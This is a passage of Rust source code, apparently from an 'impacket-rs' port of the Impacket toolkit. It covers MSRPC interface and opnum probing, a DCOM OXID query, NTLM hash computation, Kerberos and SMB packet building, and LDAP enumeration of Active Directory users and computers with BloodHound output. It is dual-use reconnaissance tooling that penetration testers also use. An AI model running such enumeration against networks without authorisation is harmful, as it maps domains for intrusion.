                            annotation: annot.to_string(),
                            description: desc.to_string(),
                        });
                    }
                }
                Ok(_) => {
                    println!("[-] MGMT returned 0 registered interfaces.");
                }
                Err(e) => {
                    println!("[-] MGMT inq_if_ids failed: {}", e);
                }
            }
        } else {
            println!("[-] MGMT interface not supported on this pipe (or access denied).");
        }

        // Phase 2: Probe WELL_KNOWN_INTERFACES
        if !mgmt_success {
            println!("[*] Falling back to probing known interfaces catalog...");
            for info in WELL_KNOWN_INTERFACES {
                if let Ok(mut t) = SmbPipeTransport::connect(
                    host,
                    &spec.domain,
                    &spec.username,
                    &cred,
                    clean_pipe,
                    info.uuid,
                    info.version_major,
                    info.version_minor,
                    spec.compat_profile,
                    DEFAULT_TIMEOUT,
                ) {
                    discovered.push(ActiveIface {
                        uuid: info.uuid,
                        vers_major: info.version_major,
                        vers_minor: info.version_minor,
                        annotation: info.short_name.to_string(),
                        description: info.description.to_string(),
                    });
                    if brute_opnums {
                        println!(
                            "\n[+] Found active interface: {} v{}.{} ({})",
                            info.uuid, info.version_major, info.version_minor, info.short_name
                        );
                        println!("    Probing opnums 0..{}...", max_opnum);
                        let results = probe_opnums(&mut t, max_opnum);
                        for (opnum, status) in results {
                            println!("      Opnum {:<2}: {}", opnum, status);
                        }
                    }
                }
            }
        } else if brute_opnums {
            for iface in &discovered {
                if let Ok(mut t) = SmbPipeTransport::connect(
                    host,
                    &spec.domain,
                    &spec.username,
                    &cred,
                    clean_pipe,
                    iface.uuid,
                    iface.vers_major,
                    iface.vers_minor,
                    spec.compat_profile,
                    DEFAULT_TIMEOUT,
                ) {
                    println!(
                        "\n[+] Probing opnums for {} v{}.{} ({})...",
                        iface.uuid, iface.vers_major, iface.vers_minor, iface.annotation
                    );
                    let results = probe_opnums(&mut t, max_opnum);
                    for (opnum, status) in results {
                        println!("      Opnum {:<2}: {}", opnum, status);
                    }
                }
            }
        }
    } else {
        // TCP endpoint scan
        println!("[*] Scanning TCP endpoint {}:{}...", host, port);

        // Phase 1: Try DCE/RPC Management Interface
        println!("[*] Probing DCE/RPC Remote Management Interface (MGMT)...");
        let mgmt_res = TcpRpcTransport::connect_and_bind(
            host,
            port,
            MGMT_INTERFACE_UUID,
            MGMT_VERSION_MAJOR,
            MGMT_VERSION_MINOR,
            DEFAULT_TIMEOUT,
        );

        let mut mgmt_success = false;
        if let Ok(transport) = mgmt_res {
            let mut mgmt = MgmtClient::new(transport);
            match mgmt.inq_if_ids() {
                Ok(if_ids) if !if_ids.is_empty() => {
                    println!("[+] MGMT inq_if_ids returned {} registered interface(s):", if_ids.len());
                    mgmt_success = true;
                    for if_id in if_ids {
                        let known = lookup_known_interface(&if_id.uuid);
                        let desc = known.map(|k| k.description).unwrap_or("Unmapped Interface");
                        let annot = known.map(|k| k.short_name).unwrap_or("Custom/Dynamic");
                        discovered.push(ActiveIface {
                            uuid: if_id.uuid,
                            vers_major: if_id.vers_major,
                            vers_minor: if_id.vers_minor,
                            annotation: annot.to_string(),
                            description: desc.to_string(),
                        });
                    }
                }
                Ok(_) => {
                    println!("[-] MGMT returned 0 registered interfaces.");
                }
                Err(e) => {
                    println!("[-] MGMT inq_if_ids failed: {}", e);
                }
            }
        } else {
            println!("[-] MGMT interface not supported on TCP/{}.", port);
        }

        // Phase 2: Probe WELL_KNOWN_INTERFACES
        if !mgmt_success {
            println!("[*] Falling back to probing known interfaces catalog...");
            for info in WELL_KNOWN_INTERFACES {
                if let Ok(mut t) = TcpRpcTransport::connect_and_bind(
                    host,
                    port,
                    info.uuid,
                    info.version_major,
                    info.version_minor,
                    DEFAULT_TIMEOUT,
                ) {
                    discovered.push(ActiveIface {
                        uuid: info.uuid,
                        vers_major: info.version_major,
                        vers_minor: info.version_minor,
                        annotation: info.short_name.to_string(),
                        description: info.description.to_string(),
                    });
                    if brute_opnums {
                        println!(
                            "\n[+] Found active interface: {} v{}.{} ({})",
                            info.uuid, info.version_major, info.version_minor, info.short_name
                        );
                        println!("    Probing opnums 0..{}...", max_opnum);
                        let results = probe_opnums(&mut t, max_opnum);
                        for (opnum, status) in results {
                            println!("      Opnum {:<2}: {}", opnum, status);
                        }
                    }
                }
            }
        } else if brute_opnums {
            for iface in &discovered {
                if let Ok(mut t) = TcpRpcTransport::connect_and_bind(
                    host,
                    port,
                    iface.uuid,
                    iface.vers_major,
                    iface.vers_minor,
                    DEFAULT_TIMEOUT,
                ) {
                    println!(
                        "\n[+] Probing opnums for {} v{}.{} ({})...",
                        iface.uuid, iface.vers_major, iface.vers_minor, iface.annotation
                    );
                    let results = probe_opnums(&mut t, max_opnum);
                    for (opnum, status) in results {
                        println!("      Opnum {:<2}: {}", opnum, status);
                    }
                }
            }
        }
    }

    println!("\n=== rpcmap Discovered Interfaces ({} total) ===", discovered.len());
    if discovered.is_empty() {
        println!("  No active RPC interfaces responded to queries on this endpoint.");
    } else {
        println!("{:<38} {:<8} {:<30} Description", "Interface UUID", "Version", "Name");
        println!("{:-<38} {:-<8} {:-<30} {:-<40}", "", "", "", "");
        for iface in &discovered {
            println!(
                "{:<38} v{}.{:<4} {:<30} {}",
                iface.uuid, iface.vers_major, iface.vers_minor, iface.annotation, iface.description
            );
        }
    }
}

fn cmd_oxidquery(args: &[String]) {
    print!("{}", version::BANNER);
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] usage: oxidquery <TARGET> [-port 135]");
            eprintln!("[-] error: {}", e);
            std::process::exit(1);
        }
    };
    let mut port = 135u16;
    for i in 1..args.len() {
        if args[i] == "-port" && i + 1 < args.len() {
            port = args[i + 1].parse().unwrap_or(135);
        }
    }
    let host = spec.effective_target_ip();
    println!("[*] Querying DCOM IObjectExporter on {}:{}...", host, port);
    match impacket_dcom::oxid_query_live(host, port, DEFAULT_TIMEOUT) {
        Ok(res) => {
            println!(
                "[+] ServerAlive2 success (COM version {}.{}, error code 0x{:08X})",
                res.com_version.major, res.com_version.minor, res.error_code
            );
            println!("\n  Network Interfaces & Bindings ({}):", res.bindings.string_bindings.len());
            for sb in &res.bindings.string_bindings {
                println!("    Address: {:<28} [{}]", sb.network_addr, sb.tower_name());
            }

            if !res.bindings.security_bindings.is_empty() {
                println!("\n  Security Bindings ({}):", res.bindings.security_bindings.len());
                for sec in &res.bindings.security_bindings {
                    let princ = if sec.princ_name.is_empty() { "<none>" } else { &sec.princ_name };
                    println!("    Authn: {:<12} Principal: {}", sec.authn_name(), princ);
                }
            }
        }
        Err(e) => {
            eprintln!("[-] oxidquery error: {}", e);
            std::process::exit(1);
        }
    }
}

fn cmd_compat_matrix() {
    print!("{}", version::BANNER);
    println!("=== Cross-Era Active Directory Compatibility Profiles (Windows 2000 - Server 2025) ===");
    for profile in [
        AdCompatProfile::LegacyWin2000,
        AdCompatProfile::UniversalAuto,
        AdCompatProfile::ModernHardened2025,
    ] {
        let dialects: Vec<&str> = SmbDialect::dialects_for_profile(profile)
            .into_iter()
            .map(|d| d.name())
            .collect();
        let etypes: Vec<&str> = KerberosEType::list_for_profile(profile)
            .into_iter()
            .map(|e| e.name())
            .collect();
        println!("\n* Profile: {}", profile.name());
        println!("  - SMBv1 Fallback Allowed : {}", profile.allows_smbv1());
        println!("  - SMB2/3 Dialects        : {}", dialects.join(", "));
        println!("  - NTLMv1 / DES Allowed   : {}", profile.allows_ntlmv1());
        println!("  - EPA Channel Binding    : {}", profile.requires_epa_channel_binding());
        println!("  - Kerberos ETypes        : {}", etypes.join(", "));
    }
}

fn cmd_parse_target(args: &[String]) {
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("Error: {}", e);
            std::process::exit(1);
        }
    };
    println!("=== Parsed Impacket Target Specification ===");
    println!("  Domain         : {}", if spec.domain.is_empty() { "<none>" } else { &spec.domain });
    println!("  Username       : {}", if spec.username.is_empty() { "<anonymous>" } else { &spec.username });
    println!("  Password       : {}", if spec.password.is_some() { "[PRESENT - zeroized on drop]" } else { "<none>" });
    println!("  Remote Host    : {}", spec.remote_name);
    println!("  Compat Profile : {}", spec.compat_profile.name());
    if let Some(h) = &spec.hashes {
        println!("  NTLM Hashes    : {} (has_lm={})", h.to_hex_pair(), h.has_lm);
    }
}

fn cmd_ntlm_hash(args: &[String]) {
    let password = args.first().map(String::as_str).unwrap_or("");
    let include_lm = args.iter().any(|a| a == "--legacy-lm");
    let hashes = compute_ntlm_hashes_with_compat(password, include_lm);
    println!("=== NTLM Cryptographic Output (include_legacy_lm={}) ===", include_lm);
    println!("  LM:NT Pair  : {}", hashes.to_hex_pair());
    println!("  LM Hash     : {}", encode_hex(&hashes.lm));
    println!("  NT Hash     : {}", encode_hex(&hashes.nt));
    let srv_chall = [0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88];
    let cli_chall = [0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff, 0x00, 0x11];
    let v1 = compute_ntlmv1_response(&hashes, &srv_chall, &cli_chall, false);
    let v1_ess = compute_ntlmv1_response(&hashes, &srv_chall, &cli_chall, true);
    let v2 = compute_ntlmv2_response(
        "Administrator", "CONTOSO", &hashes, &srv_chall, &cli_chall,
        FileTime::from_unix_secs(1_730_000_000), &[0, 0, 0, 0],
    );
    println!("  NTLMv1 DESL : {}", encode_hex(&v1.nt_challenge_response));
    println!("  NTLMv1-ESS  : {}", encode_hex(&v1_ess.nt_challenge_response));
    println!("  NTLMv2 Proof: {}", encode_hex(&v2.nt_challenge_response[..16]));
    println!("  SessBaseKey : {}", encode_hex(&v2.session_base_key));
}

fn cmd_krb5_asreq(args: &[String]) {
    let realm = args.first().map(String::as_str).unwrap_or("CONTOSO.LOCAL");
    let user = args.get(1).map(String::as_str).unwrap_or("Administrator");
    let profile = args.get(2).and_then(|s| AdCompatProfile::parse(s).ok()).unwrap_or(AdCompatProfile::UniversalAuto);
    let req = Krb5AsReq::new(realm, user, profile);
    let der = req.to_der_bytes(true);
    println!(
        "=== Kerberos v5 AS-REQ (Realm={}, User={}, Profile={}) [{} bytes] ===",
        req.realm, req.username, profile.name(), der.len()
    );
    print!("{}", hexdump(&der));
}

fn cmd_smb_negotiate(args: &[String]) {
    let profile = args.first().and_then(|s| AdCompatProfile::parse(s).ok()).unwrap_or(AdCompatProfile::UniversalAuto);
    if profile == AdCompatProfile::LegacyWin2000 {
        let pdu = build_smbv1_multiprotocol_negotiate(true);
        println!("=== Legacy SMBv1 Multi-Protocol Negotiate PDU ({} bytes) ===", pdu.len());
        print!("{}", hexdump(&pdu));
    } else {
        let pdu = build_smb2_negotiate_request(profile, [0xA1; 16]);
        println!("=== SMB2/3 Negotiate Request PDU ({}) [{} bytes] ===", profile.name(), pdu.len());
        print!("{}", hexdump(&pdu));
    }
}

fn cmd_rpc_interfaces() {
    println!("=== Built-in Active Directory MSRPC Interfaces ===");
    for iface in WELL_KNOWN_INTERFACES {
        println!(
            "  {:<18} | {:<12} | UUID: {} v{}.{} | Pipe: {:<15}",
            iface.short_name, iface.provider_binary, iface.uuid,
            iface.version_major, iface.version_minor, iface.named_pipe,
        );
    }
    println!();
    let samr = &WELL_KNOWN_INTERFACES[IFACE_SAMR];
    let bind = RpcBindPdu::new(1, samr.uuid, samr.version_major, samr.version_minor);
    let bytes = bind.to_bytes();
    println!("=== Sample MS-RPCE v5 Bind PDU for MS-SAMR ({} bytes) ===", bytes.len());
    print!("{}", hexdump(&bytes));
}

fn cmd_bench_ndr(args: &[String]) {
    let iterations: usize = args.first().and_then(|s| s.parse().ok()).unwrap_or(1_000_000);
    let pkt = BenchmarkSamrPacket {
        handle: [0x42; 20],
        access_mask: 0x000F_07FF,
        domain_name: NdrUnicodeString::new("CONTOSO.LOCAL"),
        domain_sid: RpcSid::parse("S-1-5-21-3623811015-3361044348-30300820-512").unwrap(),
    };
    let start = Instant::now();
    let mut total_bytes = 0usize;
    let mut writer = NdrWriter::with_capacity(128);
    for _ in 0..iterations {
        writer = NdrWriter::with_capacity(128);
        pkt.ndr_serialize(&mut writer);
        let mut reader = NdrReader::new(writer.as_slice());
        let decoded = BenchmarkSamrPacket::ndr_deserialize(&mut reader).unwrap();
        total_bytes += decoded.domain_name.as_str().len();
    }
    let elapsed = start.elapsed();
    let per_op_ns = elapsed.as_nanos() as f64 / iterations as f64;
    let ops_per_sec = (iterations as f64) / elapsed.as_secs_f64();
    println!("=== Compile-Time NDR Serialization + Deserialization Benchmark ===");
    println!("  Wire Size    : {} bytes", writer.len());
    println!("  Iterations   : {}", iterations);
    println!("  Total Time   : {:.3?}", elapsed);
    println!("  Latency/Op   : {:.1} ns / roundtrip (pack + unpack)", per_op_ns);
    println!(
        "  Throughput   : {:.2} million roundtrips/sec (checksum={})",
        ops_per_sec / 1_000_000.0, total_bytes
    );
}

fn cmd_completions(args: &[String]) {
    if args.is_empty() {
        eprintln!("[-] Missing shell argument.");
        eprintln!("[*] Usage: impacket-rs completions <bash|zsh|fish|powershell>");
        std::process::exit(1);
    }
    match args[0].to_ascii_lowercase().as_str() {
        "bash" => print!("{}", completions::generate_bash()),
        "zsh" => print!("{}", completions::generate_zsh()),
        "fish" => print!("{}", completions::generate_fish()),
        "powershell" | "pwsh" => print!("{}", completions::generate_powershell()),
        other => {
            eprintln!("[-] Unsupported shell: {}", other);
            eprintln!("[*] Supported shells: bash, zsh, fish, powershell");
            std::process::exit(1);
        }
    }
}

fn domain_to_base_dn(domain: &str) -> String {
    if domain.is_empty() {
        return String::new();
    }
    domain
        .split('.')
        .filter(|part| !part.is_empty())
        .map(|part| format!("DC={}", part))
        .collect::<Vec<_>>()
        .join(",")
}

fn format_filetime_str(raw_str: &str) -> String {
    let raw: u64 = match raw_str.parse() {
        Ok(v) => v,
        Err(_) => return raw_str.to_string(),
    };
    if raw == 0 || raw == 0x7FFFFFFFFFFFFFFF {
        return "<never>".to_string();
    }
    match FileTime::from_raw(raw).to_unix_secs() {
        Some(secs) => format_unix_timestamp(secs),
        None => "<never>".to_string(),
    }
}

fn format_unix_timestamp(secs: u64) -> String {
    let s = secs % 60;
    let total_m = secs / 60;
    let m = total_m % 60;
    let total_h = total_m / 60;
    let h = total_h % 24;
    let mut days = (total_h / 24) as i64;

    let mut year = 1970;
    loop {
        let leap = (year % 4 == 0 && year % 100 != 0) || (year % 400 == 0);
        let days_in_year = if leap { 366 } else { 365 };
        if days >= days_in_year {
            days -= days_in_year;
            year += 1;
        } else {
            break;
        }
    }

    let leap = (year % 4 == 0 && year % 100 != 0) || (year % 400 == 0);
    let days_in_month = [
        31,
        if leap { 29 } else { 28 },
        31,
        30,
        31,
        30,
        31,
        31,
        30,
        31,
        30,
        31,
    ];
    let mut month = 1;
    for &dim in &days_in_month {
        if days >= dim {
            days -= dim;
            month += 1;
        } else {
            break;
        }
    }
    let day = days + 1;
    format!("{:04}-{:02}-{:02} {:02}:{:02}:{:02}", year, month, day, h, m, s)
}

fn cmd_get_ad_users(args: &[String]) {
    if args.is_empty() {
        eprintln!("Usage: impacket-rs GetADUsers <TARGET> [-all] [-user <username>] [-port <port>] [-json] [-bloodhound]");
        std::process::exit(1);
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Error parsing target: {}", e);
            std::process::exit(1);
        }
    };

    let mut port: u16 = 389;
    let mut all_users = false;
    let mut target_user: Option<String> = None;
    let mut format = "text";

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-all" => {
                all_users = true;
                i += 1;
            }
            "-user" if i + 1 < args.len() => {
                target_user = Some(args[i + 1].clone());
                i += 2;
            }
            "-port" if i + 1 < args.len() => {
                if let Ok(p) = args[i + 1].parse() {
                    port = p;
                }
                i += 2;
            }
            "-format" if i + 1 < args.len() => {
                format = match args[i + 1].to_lowercase().as_str() {
                    "json" => "json",
                    "bloodhound" | "bh" => "bloodhound",
                    _ => "text",
                };
                i += 2;
            }
            "-json" | "--json" => {
                format = "json";
                i += 1;
            }
            "-bloodhound" | "--bloodhound" | "-bh" => {
                format = "bloodhound";
                i += 1;
            }
            _ => i += 1,
        }
    }

    let host = spec.effective_target_ip();
    let addr = format!("{}:{}", host, port);

    if format == "text" {
        println!("[*] Connecting to LDAP server at {}...", addr);
    }
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] Failed to connect to LDAP server at {}: {}", addr, e);
            std::process::exit(1);
        }
    };

    let bind_dn = if spec.username.is_empty() {
        String::new()
    } else if spec.username.contains('@') || spec.username.to_uppercase().contains("DC=") {
        spec.username.clone()
    } else if !spec.domain.is_empty() {
        format!("{}@{}", spec.username, spec.domain)
    } else {
        spec.username.clone()
    };

    let password = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
    if !bind_dn.is_empty() {
        if format == "text" {
            println!("[*] Performing simple LDAP bind as '{}'...", bind_dn);
        }
        if let Err(e) = client.bind_simple(&bind_dn, password) {
            eprintln!("[-] Bind failed: {}", e);
            std::process::exit(1);
        }
        if format == "text" {
            println!("[+] Bind successful");
        }
    } else {
        if format == "text" {
            println!("[*] Performing anonymous LDAP bind...");
        }
        if let Err(e) = client.bind_simple("", "") {
            eprintln!("[-] Anonymous bind failed: {}", e);
            std::process::exit(1);
        }
    }

    let base_dn = domain_to_base_dn(&spec.domain);
    let filter = if let Some(ref u) = target_user {
        filter_and(&[
            filter_equality("objectCategory", "person"),
            filter_equality("sAMAccountName", u),
        ])
    } else if all_users {
        filter_and(&[
            filter_equality("objectCategory", "person"),
            filter_present("sAMAccountName"),
        ])
    } else {
        filter_and(&[
            filter_equality("objectCategory", "person"),
            filter_present("sAMAccountName"),
            filter_present("mail"),
        ])
    };

    let attr_slice = if format == "bloodhound" {
        vec![
            "objectSid",
            "sAMAccountName",
            "distinguishedName",
            "userAccountControl",
            "servicePrincipalName",
            "msDS-AllowedToDelegateTo",
            "sIDHistory",
            "primaryGroupID",
            "mail",
            "displayName",
            "lastLogon",
            "pwdLastSet",
            "adminCount",
            "nTSecurityDescriptor",
        ]
    } else {
        vec![
            "sAMAccountName",
            "mail",
            "pwdLastSet",
            "lastLogon",
            "userAccountControl",
            "description",
        ]
    };

    if format == "text" {
        println!("[*] Querying Active Directory users (Base DN: '{}')...", base_dn);
    }
    let entries = match client.search(&base_dn, SearchScope::WholeSubtree, &filter, &attr_slice) {
        Ok(e) => e,
        Err(e) => {
            eprintln!("[-] LDAP search failed: {}", e);
            std::process::exit(1);
        }
    };

    match format {
        "bloodhound" => {
            let mut bh_users = Vec::new();
            for entry in &entries {
                if let Some(user) = impacket_ldap::bloodhound::parse_ldap_user(entry, &spec.domain) {
                    bh_users.push(user);
                }
            }
            let dump = impacket_ldap::bloodhound::BloodHoundDump {
                users: bh_users,
                computers: Vec::new(),
                groups: Vec::new(),
                domains: Vec::new(),
            };
            println!("{}", dump.to_users_json());
        }
        "json" => {
            let mut records = Vec::new();
            for entry in &entries {
                let sam = entry.get_string("sAMAccountName").unwrap_or_default();
                if sam.ends_with('$') && !all_users {
                    continue;
                }
                let mail = entry.get_string("mail").unwrap_or_default();
                let pwd_last_set = entry
                    .get_string("pwdLastSet")
                    .map(|s| format_filetime_str(&s))
                    .unwrap_or_default();
                let last_logon = entry
                    .get_string("lastLogon")
                    .map(|s| format_filetime_str(&s))
                    .unwrap_or_default();
                let uac = entry
                    .get_string("userAccountControl")
                    .and_then(|s| s.parse::<u32>().ok())
                    .unwrap_or(0);
                let desc = entry.get_string("description").unwrap_or_default();

                records.push(format!(
                    "{{\"sAMAccountName\":\"{}\",\"mail\":\"{}\",\"pwdLastSet\":\"{}\",\"lastLogon\":\"{}\",\"userAccountControl\":{},\"description\":\"{}\"}}",
                    sam.replace('\\', "\\\\").replace('"', "\\\""),
                    mail.replace('\\', "\\\\").replace('"', "\\\""),
                    pwd_last_set.replace('\\', "\\\\").replace('"', "\\\""),
                    last_logon.replace('\\', "\\\\").replace('"', "\\\""),
                    uac,
                    desc.replace('\\', "\\\\").replace('"', "\\\""),
                ));
            }
            println!("[{}]", records.join(","));
        }
        _ => {
            println!("[+] Found {} user(s):\n", entries.len());
            println!("{:<20} {:<30} {:<20} {:<20}", "sAMAccountName", "Email", "PwdLastSet", "LastLogon");
            println!("{:-<20} {:-<30} {:-<20} {:-<20}", "", "", "", "");

            for entry in &entries {
                let sam = entry.get_string("sAMAccountName").unwrap_or_default();
                if sam.ends_with('$') && !all_users {
                    continue;
                }
                let mail = entry.get_string("mail").unwrap_or_else(|| "<none>".to_string());
                let pwd_last_set = entry
                    .get_string("pwdLastSet")
                    .map(|s| format_filetime_str(&s))
                    .unwrap_or_else(|| "<never>".to_string());
                let last_logon = entry
                    .get_string("lastLogon")
                    .map(|s| format_filetime_str(&s))
                    .unwrap_or_else(|| "<never>".to_string());

                println!("{:<20} {:<30} {:<20} {:<20}", sam, mail, pwd_last_set, last_logon);
            }
        }
    }

    client.unbind().ok();
}

fn cmd_get_ad_computers(args: &[String]) {
    if args.is_empty() {
        eprintln!("Usage: impacket-rs GetADComputers <TARGET> [-all] [-computer <name>] [-port <port>] [-json] [-bloodhound]");
        std::process::exit(1);
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Error parsing target: {}", e);
            std::process::exit(1);
        }
    };

    let mut port: u16 = 389;
    let mut _all_computers = false;
    let mut target_computer: Option<String> = None;
    let mut format = "text";

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-all" => {
                _all_computers = true;
                i += 1;
            }
            "-computer" if i + 1 < args.len() => {
                target_computer = Some(args[i + 1].clone());
                i += 2;
            }
            "-port" if i + 1 < args.len() => {
                if let Ok(p) = args[i + 1].parse() {
                    port = p;
                }
                i += 2;
            }
            "-format" if i + 1 < args.len() => {
                format = match args[i + 1].to_lowercase().as_str() {
                    "json" => "json",
                    "bloodhound" | "bh" => "bloodhound",
                    _ => "text",
                };
                i += 2;
            }
            "-json" | "--json" => {
                format = "json";
                i += 1;
            }
            "-bloodhound" | "--bloodhound" | "-bh" => {
                format = "bloodhound";
                i += 1;
            }
            _ => i += 1,
        }
    }

    let host = spec.effective_target_ip();
    let addr = format!("{}:{}", host, port);

    if format == "text" {
        println!("[*] Connecting to LDAP server at {}...", addr);
    }
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] Failed to connect to LDAP server at {}: {}", addr, e);
            std::process::exit(1);
        }
    };

    let bind_dn = if spec.username.is_empty() {
        String::new()
    } else if spec.username.contains('@') || spec.username.to_uppercase().contains("DC=") {
        spec.username.clone()
    } else if !spec.domain.is_empty() {
        format!("{}@{}", spec.username, spec.domain)
    } else {
        spec.username.clone()
    };

    let password = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
    if !bind_dn.is_empty() {
        if format == "text" {
            println!("[*] Performing simple LDAP bind as '{}'...", bind_dn);
        }
        if let Err(e) = client.bind_simple(&bind_dn, password) {
            eprintln!("[-] Bind failed: {}", e);
            std::process::exit(1);
        }
        if format == "text" {
            println!("[+] Bind successful");
        }
    } else {
        if format == "text" {
            println!("[*] Performing anonymous LDAP bind...");
        }
        if let Err(e) = client.bind_simple("", "") {
            eprintln!("[-] Anonymous bind failed: {}", e);
            std::process::exit(1);
        }
    }

    let base_dn = domain_to_base_dn(&spec.domain);
    let filter = if let Some(ref c) = target_computer {
        let comp_filter = if c.ends_with('$') { c.clone() } else { format!("{}$", c) };
        filter_and(&[
            filter_equality("objectCategory", "computer"),
            filter_equality("sAMAccountName", &comp_filter),
        ])
    } else {
        filter_and(&[
            filter_equality("objectCategory", "computer"),
            filter_present("sAMAccountName"),
        ])
    };

    let attr_slice = if format == "bloodhound" {
        vec![
            "objectSid",
            "sAMAccountName",
            "distinguishedName",
            "userAccountControl",
            "msDS-AllowedToDelegateTo",
            "msDS-AllowedToActOnBehalfOfOtherIdentity",
            "sIDHistory",
            "primaryGroupID",
            "operatingSystem",
            "lastLogon",
            "pwdLastSet",
            "nTSecurityDescriptor",
        ]
    } else {
        vec![
            "sAMAccountName",
            "dNSHostName",
            "operatingSystem",
            "operatingSystemVersion",
            "pwdLastSet",
            "lastLogon",
        ]
    };

    if format == "text" {
        println!("[*] Querying Active Directory computers (Base DN: '{}')...", base_dn);
    }
    let entries = match client.search(&base_dn, SearchScope::WholeSubtree, &filter, &attr_slice) {
        Ok(e) => e,
        Err(e) => {
            eprintln!("[-] LDAP search failed: {}", e);
            std::process::exit(1);
        }
    };

    match format {
        "bloodhound" => {
            let mut bh_computers = Vec::new();
            for entry in &entries {
                if let Some(comp) = impacket_ldap::bloodhound::parse_ldap_computer(entry, &spec.domain) {
                    bh_computers.push(comp);
                }
            }
            let dump = impacket_ldap::bloodhound::BloodHoundDump {
                users: Vec::new(),
                computers: bh_computers,
                groups: Vec::new(),
                domains: Vec::new(),
            };
            println!("{}", dump.to_computers_json());
        }
        "json" => {
            let mut records = Vec::new();
            for entry in &entries {
                let sam = entry.get_string("sAMAccountName").unwrap_or_default();
                let dns = entry.get_string("dNSHostName").unwrap_or_default();
                let os = entry.get_string("operatingSystem").unwrap_or_default();
                let ver = entry.get_string("operatingSystemVersion").unwrap_or_default();
                let pwd_last_set = entry
                    .get_string("pwdLastSet")
                    .map(|s| format_filetime_str(&s))
                    .unwrap_or_default();
                let last_logon = entry
                    .get_string("lastLogon")
                    .map(|s| format_filetime_str(&s))
                    .unwrap_or_default();

                records.push(format!(
                    "{{\"sAMAccountName\":\"{}\",\"dNSHostName\":\"{}\",\"operatingSystem\":\"{}\",\"operatingSystemVersion\":\"{}\",\"pwdLastSet\":\"{}\",\"lastLogon\":\"{}\"}}",
                    sam.replace('\\', "\\\\").replace('"', "\\\""),
                    dns.replace('\\', "\\\\").replace('"', "\\\""),
                    os.replace('\\', "\\\\").replace('"', "\\\""),
                    ver.replace('\\', "\\\\").replace('"', "\\\""),
                    pwd_last_set.replace('\\', "\\\\").replace('"', "\\\""),
                    last_logon.replace('\\', "\\\\").replace('"', "\\\""),
                ));
            }
            println!("[{}]", records.join(","));
        }
        _ => {
            println!("[+] Found {} computer(s):\n", entries.len());
            println!("{:<20} {:<30} {:<25} {:<15}", "sAMAccountName", "dNSHostName", "OperatingSystem", "OSVersion");
            println!("{:-<20} {:-<30} {:-<25} {:-<15}", "", "", "", "");

            for entry in &entries {
                let sam = entry.get_string("sAMAccountName").unwrap_or_default();
                let dns = entry.get_string("dNSHostName").unwrap_or_else(|| "<none>".to_string());
                let os = entry.get_string("operatingSystem").unwrap_or_else(|| "<unknown>".to_string());
                let ver = entry.get_string("operatingSystemVersion").unwrap_or_default();

                println!("{:<20} {:<30} {:<25} {:<15}", sam, dns, os, ver);
            }
        }
    }

    client.unbind().ok();
}

fn cmd_ldapsearch(args: &[String]) {
    if args.is_empty() {
        eprintln!("Usage: impacket-rs ldapsearch <TARGET> [FILTER] [ATTRIBUTES...] [-base <DN>] [-port <PORT>]");
        eprintln!("  Example: impacket-rs ldapsearch corp.contoso.com/user:pass@dc.corp.contoso.com \"(sAMAccountName=admin*)\" cn mail");
        std::process::exit(1);
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Error parsing target: {}", e);
            std::process::exit(1);
        }
    };

    let mut port: u16 = 389;
    let mut custom_base = None;
    let mut filter_str = "(objectClass=*)".to_string();
    let mut attributes: Vec<String> = Vec::new();

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-base" if i + 1 < args.len() => {
                custom_base = Some(args[i + 1].clone());
                i += 2;
            }
            "-port" if i + 1 < args.len() => {
                if let Ok(p) = args[i + 1].parse() {
                    port = p;
                }
                i += 2;
            }
            arg if arg.starts_with('(') || (i == 1 && !arg.starts_with('-')) => {
                filter_str = arg.to_string();
                i += 1;
            }
            arg if !arg.starts_with('-') => {
                attributes.push(arg.to_string());
                i += 1;
            }
            _ => i += 1,
        }
    }

    let host = spec.effective_target_ip();
    let addr = format!("{}:{}", host, port);

    println!("[*] Connecting to LDAP server at {}...", addr);
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] Failed to connect to LDAP server at {}: {}", addr, e);
            std::process::exit(1);
        }
    };

    let bind_dn = if spec.username.is_empty() {
        String::new()
    } else if spec.username.contains('@') || spec.username.to_uppercase().contains("DC=") {
        spec.username.clone()
    } else if !spec.domain.is_empty() {
        format!("{}@{}", spec.username, spec.domain)
    } else {
        spec.username.clone()
    };

    let password = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
    if !bind_dn.is_empty() {
        println!("[*] Performing simple LDAP bind as '{}'...", bind_dn);
        if let Err(e) = client.bind_simple(&bind_dn, password) {
            eprintln!("[-] Bind failed: {}", e);
            std::process::exit(1);
        }
        println!("[+] Bind successful");
    } else {
        println!("[*] Performing anonymous LDAP bind...");
        if let Err(e) = client.bind_simple("", "") {
            eprintln!("[-] Anonymous bind failed: {}", e);
            std::process::exit(1);
        }
    }

    let base_dn = custom_base.unwrap_or_else(|| domain_to_base_dn(&spec.domain));
    let attr_refs: Vec<&str> = attributes.iter().map(String::as_str).collect();

    println!("[*] Searching Base DN '{}' with filter '{}'...", base_dn, filter_str);
    let entries = match client.search(&base_dn, SearchScope::WholeSubtree, filter_str.as_bytes(), &attr_refs) {
        Ok(e) => e,
        Err(e) => {
            eprintln!("[-] LDAP search failed: {}", e);
            std::process::exit(1);
        }
    };

    println!("[+] Found {} entry/entries:\n", entries.len());
    for entry in &entries {
        println!("dn: {}", entry.dn);
        for (attr, vals) in &entry.attributes {
            for val in vals {
